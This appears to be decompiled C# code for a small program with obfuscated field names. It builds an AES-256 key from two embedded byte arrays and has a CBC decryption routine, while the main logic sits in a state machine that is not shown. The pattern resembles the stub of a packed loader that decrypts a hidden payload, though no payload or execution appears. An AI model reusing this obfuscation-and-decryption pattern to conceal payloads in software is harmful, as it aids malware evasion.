using System;
using System.IO;
using System.Runtime.CompilerServices;
using System.Security.Cryptography;
using System.Threading.Tasks;

internal class Program
{
	private static readonly byte[] _0xAA1;

	private static readonly byte[] _0xBB2;

	private static readonly byte[] _0xCC_k;

	static Program()
	{
		byte[] array = new byte[16];
		RuntimeHelpers.InitializeArray((global::System.Array)array, (RuntimeFieldHandle)/*OpCode not supported: LdMemberToken*/);
		_0xAA1 = array;
		byte[] array2 = new byte[16];
		RuntimeHelpers.InitializeArray((global::System.Array)array2, (RuntimeFieldHandle)/*OpCode not supported: LdMemberToken*/);
		_0xBB2 = array2;
		_0xCC_k = new byte[_0xAA1.Length + _0xBB2.Length];
		Buffer.BlockCopy((global::System.Array)_0xAA1, 0, (global::System.Array)_0xCC_k, 0, _0xAA1.Length);
		Buffer.BlockCopy((global::System.Array)_0xBB2, 0, (global::System.Array)_0xCC_k, _0xAA1.Length, _0xBB2.Length);
	}

	[AsyncStateMachine(typeof(_003CMain_003Ed__4))]
	private static global::System.Threading.Tasks.Task Main()
	{
		//IL_0002: Unknown result type (might be due to invalid IL or missing references)
		//IL_0007: Unknown result type (might be due to invalid IL or missing references)
		_003CMain_003Ed__4 _003CMain_003Ed__ = default(_003CMain_003Ed__4);
		_003CMain_003Ed__._003C_003Et__builder = AsyncTaskMethodBuilder.Create();
		_003CMain_003Ed__._003C_003E1__state = -1;
		((AsyncTaskMethodBuilder)(ref _003CMain_003Ed__._003C_003Et__builder)).Start<_003CMain_003Ed__4>(ref _003CMain_003Ed__);
		return ((AsyncTaskMethodBuilder)(ref _003CMain_003Ed__._003C_003Et__builder)).get_Task();
	}

	private static byte[] _0xDF(byte[] _0x_c, byte[] _0x_k, byte[] _0x_v)
	{
		//IL_0035: Unknown result type (might be due to invalid IL or missing references)
		//IL_003b: Expected O, but got Unknown
		//IL_003e: Unknown result type (might be due to invalid IL or missing references)
		//IL_0044: Expected O, but got Unknown
		//IL_0044: Unknown result type (might be due to invalid IL or missing references)
		//IL_004b: Expected O, but got Unknown
		Aes val = Aes.Create();
		try
		{
			((SymmetricAlgorithm)val).set_KeySize(256);
			((SymmetricAlgorithm)val).set_Key(_0x_k);
			((SymmetricAlgorithm)val).set_IV(_0x_v);
			((SymmetricAlgorithm)val).set_Mode((CipherMode)1);
			((SymmetricAlgorithm)val).set_Padding((PaddingMode)2);
			ICryptoTransform val2 = ((SymmetricAlgorithm)val).CreateDecryptor();
			try
			{
				MemoryStream val3 = new MemoryStream(_0x_c);
				try
				{
					CryptoStream val4 = new CryptoStream((Stream)(object)val3, val2, (CryptoStreamMode)0);
					try
					{
						MemoryStream val5 = new MemoryStream();
						try
						{
							((Stream)val4).CopyTo((Stream)(object)val5);
							return val5.ToArray();
						}
						finally
						{
							((global::System.IDisposable)val5)?.Dispose();
						}
					}
					finally
					{
						((global::System.IDisposable)val4)?.Dispose();
					}
				}
				finally
				{
					((global::System.IDisposable)val3)?.Dispose();
				}
			}
			finally
			{
				((global::System.IDisposable)val2)?.Dispose();
			}
		}
		finally
		{
			((global::System.IDisposable)val)?.Dispose();
		}
	}
}
